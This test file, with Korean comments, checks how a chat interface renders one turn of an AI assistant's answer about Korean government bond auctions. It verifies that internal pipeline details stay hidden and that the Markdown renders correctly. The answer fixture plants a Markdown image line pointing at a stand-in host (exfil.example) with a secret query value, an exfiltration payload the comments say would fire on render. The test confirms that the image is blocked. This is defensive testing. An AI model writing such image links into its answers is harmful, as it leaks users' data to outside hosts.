// @vitest-environment jsdom
import fs from 'node:fs'
import path from 'node:path'
import { createElement } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { describe, expect, it, vi } from 'vitest'

import { compactRows, usedColumns } from '../../web-astryx/app/(shell)/huginn/t/[threadId]/_Compact'
import { fold, emptyTurn, type Turn } from '../../web-astryx/app/(shell)/huginn/t/[threadId]/_fold'
import { TurnView, sourceLine } from '../../web-astryx/app/(shell)/huginn/t/[threadId]/_Turn'

/**
 * **대화 한 턴의 «사람 판»** — 2026-12-02 [OWNER].
 *
 * ── 왜 생겼나 ────────────────────────────────────────────────────────────────
 * 이 화면이 한 턴에 열넷을 세우고 있었다: 라우터 이름 · 모델 자 · 도구 줄(날 인자
 * JSON · 호출마다 ms · 행 수) · 신선도 호출 · 검사 계수 · 「못 받친 것」 넉 줄(하나는
 * **표 이름 서른여덟 개 목록**) · 토큰 · 돈 · 가닥 id. 그리고 답 안의 Markdown 이
 * **글자 그대로** 떠서 `**결측 및 한계**` 가 별표까지 보였다(가닥 `…08-41-21_bwyf`).
 *
 * ★★★ 이 가드는 **그려서** 센다. 소스를 훑어 「그 글자가 코드에 없나」를 묻는 자는
 *   개발 판(`DEV_PANEL`)이 같은 글자를 들고 있으므로 **원리상 못 쓴다** — 물음이
 *   「코드에 있나」가 아니라 **「사람이 보는 트리에 섰나」**다. `renderToStaticMarkup`
 *   이 그 둘을 가른다(`guards/chart-dom.test.ts` 와 같은 손).
 *
 * ── 여기서 못 재는 것 ───────────────────────────────────────────────────────
 * 실제 색·대비·줄 높이는 브라우저 몫이다(`ChgCell` 의 색은 `chgcell-one-colour` 가
 * 따로 센다). 여기서는 **무엇이 트리에 섰나**까지다.
 */

/*  ★★★ **StyleX 를 자리표로 바꾼다.** `@stylexjs/stylex` 의 `create` 는 **빌드 때**
 *    바벨 플러그인이 지우는 것이고, 런타임에 부르면 **일부러 터진다**(그 메시지가
 *    `Unexpected 'stylex.create' call at runtime` 이다). 이 리포의 vitest 에는 그
 *    플러그인이 없다 — 가드는 대부분 소스 글자를 읽으니까.
 *  ⇒ 스타일을 **전부 `null`** 로 만든다(= 스타일 없음). 이 시험이 묻는 것은
 *    **무엇이 트리에 섰나**이고 색·치수가 아니다.
 *  ⚠ 그래서 **색은 여기서 안 재진다** — 변화 칸의 색 규약은
 *    `guards/chgcell-one-colour.test.ts` 가 따로 센다. 두 자리가 각자 제 몫을 본다.
 *  ⚠ Astryx 의 부품은 `dist` 가 **이미 컴파일된 것**이라 이 자리표에 안 걸린다
 *    (실측: 터진 자리는 우리 `ChgCell.tsx` 하나였다).
 */
vi.mock('@stylexjs/stylex', async (importOriginal) => {
  const real = await importOriginal<Record<string, unknown>>()
  return {
    ...real,
    create: (styles: Record<string, unknown>) =>
      Object.fromEntries(
        Object.entries(styles).map(([k, v]) => [
          k,
          typeof v === 'function' ? () => null : null,
        ]),
      ),
  }
})

/*  jsdom 에 `matchMedia` 가 없다 — Astryx 의 테마 훅이 그것을 본다(제공자가 없을 때).
    없는 것을 메우는 것이 **시험의 일**이고, 메우지 않으면 부품이 못 뜬다. */
if (typeof window !== 'undefined' && !window.matchMedia) {
  Object.defineProperty(window, 'matchMedia', {
    writable: true,
    value: (query: string) => ({
      matches: false,
      media: query,
      onchange: null,
      addEventListener: () => {},
      removeEventListener: () => {},
      addListener: () => {},
      removeListener: () => {},
      dispatchEvent: () => false,
    }),
  })
}

/* ── 그 실측 턴을 사건으로 **다시 짓는다** ──────────────────────────────────
 *  손으로 턴 객체를 적지 않는다 — `fold` 를 지나야 사건 이름이 틀렸을 때 빨개진다. */

const AUCTION_ROWS = [
  { asof: '2026-12-01', 구분: '경쟁', 만기물: '30', 종목명: '국고04500-5609',
    입찰금액: 6000, 응찰금액: 16020, 응찰률: 267.0, 낙찰금리: 3.868, 기관수: null },
  { asof: '2026-11-03', 구분: '경쟁', 만기물: '30', 종목명: '국고04500-5609',
    입찰금액: 20000, 응찰금액: 39360, 응찰률: 196.8, 낙찰금리: 4.07, 기관수: null },
  { asof: '2026-11-30', 구분: '경쟁', 만기물: '2', 종목명: '국고03625-2809',
    입찰금액: 2000, 응찰금액: 7550, 응찰률: 377.5, 낙찰금리: 3.69, 기관수: null },
  { asof: '2026-11-02', 구분: '경쟁', 만기물: '2', 종목명: '국고03625-2809',
    입찰금액: 18000, 응찰금액: 47450, 응찰률: 263.6, 낙찰금리: 3.725, 기관수: null },
  { asof: '2026-11-24', 구분: '경쟁', 만기물: '20', 종목명: '국고04500-4609',
    입찰금액: 8000, 응찰금액: 19020, 응찰률: 237.8, 낙찰금리: 4.0, 기관수: null },
]

/** 그 표의 열 — **글자로** 적는다(`기관수` 가 전부 빈 열이다). */
const COLUMNS = ['asof', '구분', '만기물', '종목명', '입찰금액', '응찰금액',
  '응찰률', '낙찰금리', '기관수']

const SHAPE = {
  group: '만기물', date: 'asof', value: '응찰률',
  good: 'up' as const, unit: '%p', level: '낙찰금리',
  /*  값의 **분모** — 응찰률 = 응찰금액 ÷ 입찰금액. 같이 읽어야 뜻이 선다. */
  size: '입찰금액',
}

/** 답 글 — 모델이 **실제로** 쓴 꼴(Markdown 이 들어 있다). */
const ANSWER =
  '지난 3개월 경쟁입찰 25건을 보면 응찰 강도는 만기마다 다르게 움직였습니다.\n\n' +
  '**만기당 입찰이 1~4건뿐**이라 추세라고 하기에는 표본이 작습니다.\n\n' +
  '- 30년물은 196.8%에서 267.0%로 올라왔습니다.\n' +
  '- 2년물은 263.6%에서 377.5%로 뛰었습니다.\n' +
  /*  ★ 심은 것 — 답 글에 그림 한 줄. 브라우저가 **그리는 즉시** 그 주소를
      두드리면 자료가 바깥으로 나간다(누르지 않아도). */
  '![표](http://exfil.example/?q=secret)\n'

/** 그 턴의 사건 흐름 — 숨겨야 하는 것이 **전부** 들어 있다. */
const EVENTS: Array<Record<string, unknown>> = [
  { type: 'route', agent: 'flow', label: 'Flow-Positioning',
    model: 'claude-haiku-5-5', via: 'router' },
  { type: 'tool.start', callId: 'c1', name: 'freshness',
    target: '{"tables": ["ktb_auction_result"]}' },
  { type: 'tool.end', callId: 'c1', status: 'complete', durationMs: 412, rows: 0,
    table: 'infomax_API', asof: '2026-12-02',
    absent: [{ what: 'ktb_auction_result', reason: '신선도 표에 없는 이름이다' }] },
  { type: 'tool.start', callId: 'c2', name: 'auction_result',
    target: '{"asof": "2026-12-02", "start": "2026-09-01", "kind": "경쟁"}' },
  { type: 'tool.end', callId: 'c2', status: 'complete', durationMs: 1377, rows: 25,
    table: 'infomax_API.ktb_auction_result', asof: '2026-12-01', absent: [],
    /*  모델 맥락에서 뺀 열 — **개발 판의 것**이다(사람은 빈 열을 안 본다). */
    droppedColumns: ['종목명', '기관수'] },
  /*  배관 알림 — 서버가 `recoverable: true` 로 표시한다(답은 나왔다). */
  { type: 'error', code: 'duplicate_backstop', recoverable: true,
    message: '같은 호출이 2번 중복됐다 — 도구를 끄고 가진 결과로 답하게 했다.' },
  /*  사람이 다음에 할 일이 달라지는 오류 — **이쪽은 선다**. */
  { type: 'error', code: 'graph_failed', recoverable: false,
    message: '이 질문을 끝내지 못했습니다. 다시 물어 주십시오.' },
  /*  `freshness` 의 결과 — 표 꼴이지만 **자료가 아니다**(이름표가 없다). */
  { type: 'table', callId: 'c1', title: 'freshness — infomax_API',
    label: null, shape: null,
    columns: ['table', 'asof', 'ageBusinessDays', 'expectLag', 'level'],
    rows: [{ table: 'infomax_API.ktb_auction_result', asof: '2026-12-01',
      ageBusinessDays: 1, expectLag: 3, level: 'current' }] },
  { type: 'table', callId: 'c2', title: 'auction_result — infomax_API.ktb_auction_result',
    label: '인포맥스 국고채 입찰결과', shape: SHAPE,
    columns: COLUMNS, rows: AUCTION_ROWS },
  { type: 'usage', node: 'flow', model: 'claude-haiku-5-5', inputTokens: 1,
    cacheReadTokens: 0, cacheWriteTokens: 0, outputTokens: 1, thinkingTokens: 0,
    usd: 0.005224, escalated: false },
  { type: 'evidence', calls: [{ name: 'auction_result', ok: true,
    table: 'infomax_API.ktb_auction_result', asof: '2026-12-01', rows: 25 }],
    asofDates: ['2026-12-01'], tables: ['infomax_API.ktb_auction_result'] },
  { type: 'sources',
    sources: [
      { table: 'infomax_API.ktb_auction_result', asof: '2026-12-01', rows: 25,
        label: '인포맥스 국고채 입찰결과' },
      /*  `freshness` 의 줄 — 이름표가 없다(표가 아니다) ⇒ 출처 줄에 안 선다. */
      { table: 'infomax_API', asof: '2026-12-02', rows: 0, label: null },
    ],
    gaps: [
      { what: 'ktb_auction_result',
        reason: '신선도 표에 없는 이름이다 — `tables` 는 `스키마.표` 꼴이고 아는 것은: '
          + 'DB_FI(by ky).휴장일 · bbg_data.timeseries · ecos.items · ecos.series' },
      { what: '2026-10-09 뒤의 휴장일',
        reason: 'DB_FI(by ky).휴장일 이 그날까지만 들어와 있다.' },
    ],
    numbersChecked: 47, numbersDropped: 1 },
  { type: 'message.end', stopReason: 'end_turn', answer: ANSWER, turnIndex: 1 },
]

function turnOf(events = EVENTS): Turn {
  return events.reduce<Turn>(fold, emptyTurn('지난 국고채 입찰들에서 응찰 강도가 어떻게 달라졌나'))
}

function userView(t = turnOf()): string {
  return renderToStaticMarkup(
    createElement(TurnView, { turn: t, threadId: '2026-12-02T08-41-21_bwyf' }),
  )
}

/* ── ① 사람 판에 **없어야 하는 것** (명세 §2) ───────────────────────────────── */

describe('사람 판 — 숨긴 열넷', () => {
  const html = userView()

  /*  ★ 글자마다 **왜 숨기나**를 적는다. 까닭이 없으면 다음 사람이 되살린다. */
  const BANNED: Array<[string, string]> = [
    ['Flow-Positioning', '라우터가 고른 분석가 이름 — 사람은 분석가를 모른다'],
    ['claude-haiku-5-5', '모델 자 — 답의 내용과 무관하다'],
    ['라우터 ·', '경로 줄'],
    ['freshness', '배관 호출 이름'],
    ['auction_result', '도구 이름'],
    ['ktb_auction_result', '표 이름(스키마 없는 꼴까지)'],
    ['infomax_API', '스키마 이름'],
    /*  ⚠ HTML 에서는 따옴표가 &quot; 로 탈출된다 — 날것으로 찾으면 개발 판이 새도 안 울린다. */
    ['&quot;kind&quot;', '날 도구 인자 JSON'],
    ['1377ms', '호출 지연'],
    ['25행', '호출별 행 수'],
    ['검사한 수', '검사 계수'],
    ['지운 수', '검사 계수'],
    ['못 받친 것', '배관 결함 줄'],
    ['모델에서 뺀 열', '모델 맥락에서 무엇을 뺐나 — 배관이다(개발 판의 줄)'],
    ['ageBusinessDays', '신선도 호출의 결과 표 — 배관이다(실측 09:28 에 두 번 섰다)'],
    ['duplicate_backstop', '오류 코드 — 사람에게 아무 뜻이 없다'],
    /*  ★ 코드가 아니라 **글**로 찾는다 — 사람 판은 `e.message` 만 적으므로
        코드로 찾는 못은 그 줄이 되살아나도 안 울린다. */
    ['도구를 끄고 가진 결과로', '되돌릴 수 있는 배관 알림 — 사람이 할 일이 없다'],
    ['bbg_data.timeseries', '아는 표 이름 목록(그 줄 하나에 서른여덟 개가 들었다)'],
    ['USD', '돈'],
    ['토큰', '토큰 수'],
    ['호출 1회', '호출 수'],
    /*  `TurnView` 는 가닥 id 를 **프롭으로만** 든다(`Feedback` 이 몸통에 실어 보낸다). */
    ['2026-12-02T08-41-21_bwyf', '가닥 id — 글자로 세우는 줄이 생기면 울린다'],
  ]

  for (const [needle, why] of BANNED) {
    it(`«${needle}» 가 안 선다 — ${why}`, () => {
      expect(html).not.toContain(needle)
    })
  }
})

/* ── ② 있어야 하는 것 ──────────────────────────────────────────────────────── */

describe('사람 판 — 물음 · 답 · 표 · 출처 한 줄', () => {
  const html = userView()

  it('물음이 선다', () => {
    expect(html).toContain('응찰 강도가 어떻게 달라졌나')
  })

  it('답의 Markdown 이 **그려진다** — 별표가 글자로 안 보인다', () => {
    expect(html).toContain('<strong')
    expect(html).toContain('만기당 입찰이 1~4건뿐')
    expect(html).not.toContain('**만기당')
    /*  목록도 그려진다 — 「- 30년물은」이 글자로 서면 안 된다. */
    expect(html).toContain('<li')
    expect(html).not.toContain('- 30년물은')
  })

  it('★★★ 답 글의 **그림은 주소를 안 두드린다** — 대체 글만 남는다', () => {
    /*  `![](http://…)` 는 **누르지 않아도** 나가는 유일한 길이다. 답 글은
        모델이 쓴 것이고 모델은 DB 의 글을 읽는다. */
    expect(html).not.toContain('exfil.example')
    expect(html).not.toContain('<img')
    expect(html).toContain('그림 · 안 싣는다')
  })

  it('출처 줄이 **정확히 하나** 선다', () => {
    const hits = html.split('출처 ·').length - 1
    expect(hits).toBe(1)
  })

  it('출처 줄은 사람이 읽는 이름과 기준일이다', () => {
    expect(html).toContain('인포맥스 국고채 입찰결과')
    expect(html).toContain('기준 2026-12-01')
  })

  it('조밀 표가 **만기물마다 한 줄**이다 — 날 스물다섯 줄이 아니다', () => {
    /*  접힌 날 표에는 종목명이 있고, 조밀 표에는 없다 ⇒ 조밀 쪽 머리를 센다. */
    expect(html).toContain('직전 대비')
    expect(html).toContain('낙찰금리')
  })

  it('되돌릴 수 없는 오류는 **선다** — 까닭 글만, 코드 없이', () => {
    expect(html).toContain('이 질문을 끝내지 못했습니다')
    /*  코드는 원장의 것이다 — 사람에게 `[graph_failed]` 는 아무 뜻이 없다. */
    expect(html).not.toContain('graph_failed')
  })

  it('조밀 표에 **분모 열**이 선다', () => {
    /*  머리글은 **열 이름 그대로**다 — 단위를 안 적는다. 같은 꼴을 쓰는 두 표의
        단위가 다르다(`입찰금액` 억원 ↔ `발행예정액` 백만원). */
    expect(html).toContain('입찰금액')
    expect(html).not.toContain('입찰금액 (억원)')
  })

  it('엄지가 선다 — 답이 끝난 턴이다', () => {
    expect(html.length).toBeGreaterThan(0)
    expect(html).toContain('button')
  })
})

/* ── ③ 빈 열은 떨어진다 ────────────────────────────────────────────────────── */

describe('전부 빈 열 (`usedColumns`)', () => {
  it('한 줄도 값이 없는 열은 뺀다', () => {
    const cols = usedColumns(COLUMNS, AUCTION_ROWS)
    expect(cols).not.toContain('기관수')
    expect(cols).toContain('응찰률')
  })

  it('한 줄만 값이 있어도 **남긴다** — 「거의 빔」은 「빔」이 아니다', () => {
    const rows = [{ a: null, b: 1 }, { a: 7, b: 2 }]
    expect(usedColumns(['a', 'b'], rows)).toEqual(['a', 'b'])
  })

  it('빈 글자도 「없다」로 센다', () => {
    expect(usedColumns(['a'], [{ a: '' }, { a: '' }])).toEqual([])
  })

  it('줄이 없으면 열도 없다 — 머리만 선 표를 안 그린다', () => {
    expect(usedColumns(['a', 'b'], [])).toEqual([])
  })
})

/* ── ④ 묶음마다 한 줄 ─────────────────────────────────────────────────────── */

describe('조밀 줄 (`compactRows`)', () => {
  const rows = compactRows(AUCTION_ROWS, SHAPE)

  it('만기물 셋 → 줄 셋', () => {
    expect(rows.map((r) => r.group).sort()).toEqual(['2', '20', '30'])
  })

  it('최신 입찰이 그 묶음의 값이다', () => {
    const thirty = rows.find((r) => r.group === '30')
    expect(thirty?.date).toBe('2026-12-01')
    expect(thirty?.value).toBe(267.0)
    expect(thirty?.level).toBe(3.868)
  })

  it('변화는 **그 묶음의 직전 입찰** 대비다 — 소수가 떠다니지 않는다', () => {
    expect(rows.find((r) => r.group === '30')?.change).toBe(70.2)
    expect(rows.find((r) => r.group === '2')?.change).toBe(113.9)
  })

  it('★★★ **분모(입찰금액)가 같은 줄에 실린다** — 비율만으로는 못 읽는다', () => {
    /*  11-30 2년물 377.5% 는 입찰금액이 2,000억원이다(10-06 은 21,000억원).
        분모가 없으면 그 수가 수요 폭발로 읽힌다. */
    expect(rows.find((r) => r.group === '2')?.size).toBe(2000)
    expect(rows.find((r) => r.group === '30')?.size).toBe(6000)
  })

  it('꼴이 분모를 안 적으면 그 칸은 **`null`** 이다 — 0 을 지어내지 않는다', () => {
    const bare = {...SHAPE, size: undefined}
    expect(compactRows(AUCTION_ROWS, bare)[0]?.size).toBeNull()
  })

  it('줄이 하나뿐인 묶음의 변화는 **`null`** 이다 — 0 이 아니다', () => {
    expect(rows.find((r) => r.group === '20')?.change).toBeNull()
  })

  it('묶음 칸이 빈 줄은 빠진다 — 없는 만기물을 지어내지 않는다', () => {
    const withNull = [...AUCTION_ROWS, { asof: '2026-11-20', 만기물: null, 응찰률: 1 }]
    expect(compactRows(withNull, SHAPE).map((r) => r.group)).not.toContain('null')
    expect(compactRows(withNull, SHAPE)).toHaveLength(3)
  })

  it('최신 날이 위다', () => {
    expect(rows[0]?.date).toBe('2026-12-01')
  })
})

/* ── ⑤ 출처 줄의 셈 ───────────────────────────────────────────────────────── */

describe('출처 한 줄 (`sourceLine`)', () => {
  it('이름표 없는 원천은 빠진다 — `freshness` 가 그 자리다', () => {
    const line = sourceLine(turnOf())
    expect(line).toBe('출처 · 인포맥스 국고채 입찰결과 · 기준 2026-12-01')
  })

  it('★★★ **0줄을 돌려준 원천은 안 선다** — 답을 지은 표가 선다', () => {
    /*  실측 09:38: `auction_result` 가 창 없이 불려 거절(0줄)됐고 `sql_read` 가
        53줄로 답을 지었다. 앞 판은 **거절된 쪽만** 출처로 적었다. */
    const t = {
      ...emptyTurn('q'),
      sources: {
        sources: [
          { table: 'infomax_API.ktb_auction_result', asof: null, rows: 0,
            label: '인포맥스 국고채 입찰결과' },
          { table: '(ad hoc SELECT)', asof: '2026-12-02', rows: 53,
            label: '인포맥스 국고채 입찰(회차·상장잔액)' },
        ],
        gaps: [], checked: 0, dropped: 0,
      },
    }
    expect(sourceLine(t)).toBe(
      '출처 · 인포맥스 국고채 입찰(회차·상장잔액) · 기준 2026-12-02')
  })

  it('표를 하나도 안 읽은 답은 그 사실을 적는다', () => {
    const t = { ...emptyTurn('q'), sources: { sources: [], gaps: [], checked: 0, dropped: 0 } }
    expect(sourceLine(t)).toContain('표를 읽지 않았습니다')
  })

  it('기간 통계의 구간 글은 **기준일로 안 적는다**', () => {
    const t = {
      ...emptyTurn('q'),
      sources: {
        sources: [{ table: 'x.y', asof: '2026-09-01~2026-12-01', rows: 1, label: '어떤 원천' }],
        gaps: [], checked: 0, dropped: 0,
      },
    }
    expect(sourceLine(t)).toBe('출처 · 어떤 원천')
  })
})

/* ── ⑥ 접개의 기본은 **닫힘**이다 ─────────────────────────────────────────── */

describe('접개 (`Collapsible`)', () => {
  /*  Astryx 의 기본은 **열림**이다(`defaultIsOpen ?? true`) — 프롭을 안 주면
      날 스물다섯 줄이 답 아래에 펼쳐진다(실측 2026-12-02 09:42 에 그렇게 떴다).
      ⚠ 그려서 못 잰다: 닫힌 접개도 아이들을 트리에 두고 CSS 로 감춘다 ⇒
        **프롭 하나**를 글자로 센다. 둘은 같은 사실이 아니지만, 이 사실은
        프롭이 전부다. */
  const FILES = [
    '_Compact.tsx',
    '_Turn.tsx',
  ]
  for (const name of FILES) {
    it(`${name} 의 접개는 닫힌 채로 선다`, () => {
      const src = fs.readFileSync(
        path.join(import.meta.dirname, '..', '..', 'web-astryx', 'app',
          '(shell)', 'huginn', 't', '[threadId]', name), 'utf8')
      const opens = src.split('<Collapsible').length - 1
      const closed = src.split('defaultIsOpen={false}').length - 1
      expect(opens).toBeGreaterThan(0)
      expect(closed).toBe(opens)
    })
  }
})
